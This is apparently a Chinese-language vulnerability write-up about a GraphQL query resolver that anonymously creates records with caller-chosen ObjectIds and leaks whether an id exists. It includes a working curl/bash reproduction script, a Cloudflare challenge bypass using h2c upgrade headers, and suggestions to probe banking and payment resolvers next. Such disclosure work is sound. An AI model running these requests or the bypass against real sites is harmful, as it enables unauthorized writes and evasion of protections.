# GraphQL 只读 query 的匿名 get-or-create：主键由调用方指定 + id 存在性 oracle

## 一、一句话结论

某 GraphQL 端点上，**语义上是只读 query** 的 resolver（形如 `getXxxById(id, site)`），
在匿名（无 Cookie / 无 Authorization）且有 `site=<某个品牌分片>` 时实际执行 **get-or-create 写语义**：

| 传入的 id | 服务端行为 |
|---|---|
| 不存在的 24hex | 以该 24hex 为 `_id` **创建**文档并持久化，返回该 id |
| 已被他人占用的 24hex | 插入冲突 → **改铸新 ObjectId**（ts 前缀 = 请求时刻）并返回新 id |
| 带合法会话时 | 按会话定位，传入 id **完全被忽略** |

⇒ 组合出三个能力：**① 匿名写入原语；② 调用方可控主键（可预先占位任意 24hex）；③ id 存在性 oracle**。

定级 low（不夸大）：创建出的对象无属主、不被任何账号引用、不进入资金/PII 流程；
该类型未实现 Node 接口、无 profileId/userId/email 字段 ⇒ 无法反向读他人。
真正价值是**方法论**：证明该端点存在「匿名无属主上下文仍可落库、且主键可控」的 resolver 家族。

## 二、前置条件

- 零账号 / 零会话 / 零 Authorization。
- 若前置 Cloudflare managed challenge，需 `--http1.1 --noproxy '*'` +
  `-H 'Connection: Upgrade' -H 'Upgrade: h2c'` + 真实浏览器 UA（复用免挑战信道）。
- id 变量是 **GraphQL 全局 id**（base64），形如：
  `base64("<TypeName>:<24 位十六进制>")`。
- 请求间隔 ≥3–5s，避免触发 CF 限速（429）。
- 需要一个**真实存在且匿名可达的 `site` 分片值**（本类端点常按品牌分片：
  `site=<brand>` 时行为与 `site=<另一 brand>` 完全不同，**不可外推**）。

## 三、复现步骤

```bash
T=https://<target>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 便捷函数：传 24hex，自动 base64 成 gid 后发 query
Q='query Q($id:ID,$site:String){ sportsbetPreferences{ getUserPreferencesById(id:$id, site:$site){ id language currency } } }'

send() {  # $1 = 24hex, $2 = site
  local gid; gid=$(printf '%s' "SportsbetPreferencesUserPreference:$1" | base64 -w0)
  curl -sS --http1.1 --noproxy '*' -A "$UA" \
    -H 'Connection: Upgrade' -H 'Upgrade: h2c' \
    -H 'Content-Type: application/json' -X POST "$T/graphql" \
    -d "$(printf '{"query":%s,"variables":{"id":"%s","site":"%s"}}' \
          "$(printf '%s' "$Q" | python3 -c 'import json,sys;print(json.dumps(sys.stdin.read()))')" \
          "$gid" "$2")" \
    -w '\n--- %{http_code} %{size_download}B\n'
}

# ── Step 1 匿名传不存在的 24hex ⇒ 服务端以该 id 为 _id 创建并返回
send 000000000000000000000000 sportsbet
#   200 / 183B / sha=c9bf8695f089c522
#   {"data":{"sportsbetPreferences":{"getUserPreferencesById":{
#      "id":"<base64 回显 == 传入值>","language":"ja","currency":"BTC"}}}}

# ── Step 2 独立进程、无 cookie 重发同一 id ⇒ 应逐字节同 sha（真落库判据）
sleep 5; send 000000000000000000000000 sportsbet | tee z2.json
#   200 / 183B / sha 与 Step1 完全一致（c9bf8695f089c522）

# ── Step 3 换随机 24hex ⇒ 不同默认值（排除硬编码合成）
R=$(head -c 24 /dev/urandom | od -An -tx1 | tr -d ' \n' | cut -c1-24)
send "$R" sportsbet      # 例：7f3a91c4b2d84e6a05c1f9d7 → language=en / currency=USDT
sleep 5; send "$R" sportsbet   # 再发一次，sha 应一致

# ── Step 4 传已被他人占用的 id ⇒ 返回新铸 ObjectId（存在性 oracle）
send <他人已占用的24hex> sportsbet
#   200，但返回 id 的 24hex ≠ 传入值，且 ObjectId 前 8 hex = 请求时刻 unix ts
#   ⇒ 未占用 → 原样采用；已占用 → 改铸。两分支可区分「某 id 是否已存在」

# ── Step 5 对照：带合法 Bearer ⇒ 传入 id 被忽略（有属主走另一分支）
curl -sS --http1.1 --noproxy '*' -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -H 'Content-Type: application/json' \
  -H "Authorization: Bearer <own JWT>" -X POST "$T/graphql" -d '<同 Step1 body>'
#   200，返回的是**会话本人**的对象，与传入 id 无关

# ── Step 6 边界：确认无跨账号读能力（防超卖）
#   a) node(id: "<TypeName>:<他人id>") 三态是否均 500/空
#   b) 该类型是否返回 profileId / userId / email 字段（均空 ⇒ 无法反向定位他人）
```

## 四、判据表

| 观测 | 结论 |
|---|---|
| 传入的 24hex **原样出现在**返回 `id` 中 | 主键被采用（caller-controlled PK 成立） |
| 同一 id 由**两个独立进程**（无 cookie、无共享状态）调用，响应**逐字节同 sha** | 文档真实持久化，不是每次合成响应（**决定性判据**） |
| 不同 id 得到**不同默认值**（ja/BTC vs en/USDT） | 不是硬编码模板，服务端按 id 分桶生成 |
| 传已占用 id → 返回**新铸 ObjectId**（前 8 hex = 请求时刻） | 存在真实 insert 分支 + id 存在性 oracle |
| 带合法会话时返回会话本人对象、传入 id 被忽略 | 有属主走另一代码路径；匿名新建是独立分支 |
| `site` 换一个品牌分片后行为从「恒 null」变「能创建」 | site 是真实分片键，**结论不可跨分片外推** |

## 五、失败时的常见原因

1. **403 `Cf-Mitigated: challenge` / "Just a moment..."**
   → 没加 `Connection: Upgrade` + `Upgrade: h2c`，或没加 `--http1.1 --noproxy '*'`，
   或 UA 不是真实浏览器串。先打一次基线确认 challenge 在位，再加头。
2. **`getXxxById` 恒返回 null**
   → 极可能是 `site` 分片不对。本类端点按品牌分片，换 `site` 值再试；
   不要因为一个分片全 null 就判定"只读且不落库"。
3. **两次调用 sha 不同**
   → 说明确实没有持久化（或每次 createdAt/resolver 内嵌了随机量）。这时要看**返回 id 是否等于传入 id**
   （id 相同但 body 有随机字段，仍可能已落库）；纯合成响应里 id 通常恒为 null 或新铸。
4. **传任意 id 都被改铸新 ObjectId**
   → 说明服务端根本没采用传入值（严格 get-or-create 会"存在→返回旧的，不存在→用传入的"）；
   此时只有 oracle 能力，没有可控主键能力，不要写成"可占位"。
5. **429 / 5xx**
   → CF 限速，间隔拉到 ≥5s，串行，别并发。
6. **误判为 IDOR**
   → 必须做 Step 5 对照（带会话时 id 被忽略）+ Step 6（node 接口/属主字段是否可读）。
   匿名创建 ≠ 能读他人。本条实测**不构成**跨账号 IDOR。

## 六、影响与后续方向（按性价比）

1. **匿名数据灌入 / 占位**：可匿名批量创建任意 id 的文档；若下游某处按 id 读取且不做属主校验，
   则形成"先占位再被消费"的链。**必须逐点验证下游是否消费无属主对象**，不要默认。
2. **id 存在性 oracle**：批量探测某 24hex 是否已被真实用户占用（本类场景下 24hex 后 16 hex 随机，
   真实用户对象不可枚举，因此该 oracle 的价值有限——如实记录，别夸大）。
3. **同族 resolver 排查（最高价值）**：这证明该端点存在「匿名落库 + 主键可控」的 resolver 家族。
   应对**同级命名空间**（如 `banking*` / `address*` / `paymentSession*`）逐个按同模式验证，
   看是否会创建出**带属主语义的对象**（那才是真正能打通资金链路的前置）。
   ⚠ 写面探测务必单发、可定位、不批量，避免污染生产数据。
4. **site 分片即独立攻击面**：同一 query 在不同 `site` 值下走完全不同代码路径，
   把所有品牌分片各测一遍是低成本高回报。

## 七、证伪条件

出现任一现象则本判定需复核：

- 同一 id 两次独立匿名调用返回**不同 sha 或不同 id**（未持久化）。
- 传入的 24hex **从未**原样出现在返回 id 中（主键不被采用）。
- `node(id: <TypeName>:<他人id>)` 能匿名读到他人对象（则升级为 IDOR，不是 low）。
- 带合法 token 时返回对象**随传入 id 变化**（有会话分支也消费 id）。
- 该类型返回 `profileId`/`userId`/`email` 等属主字段（则泄露面判定为阳，需重新定级）。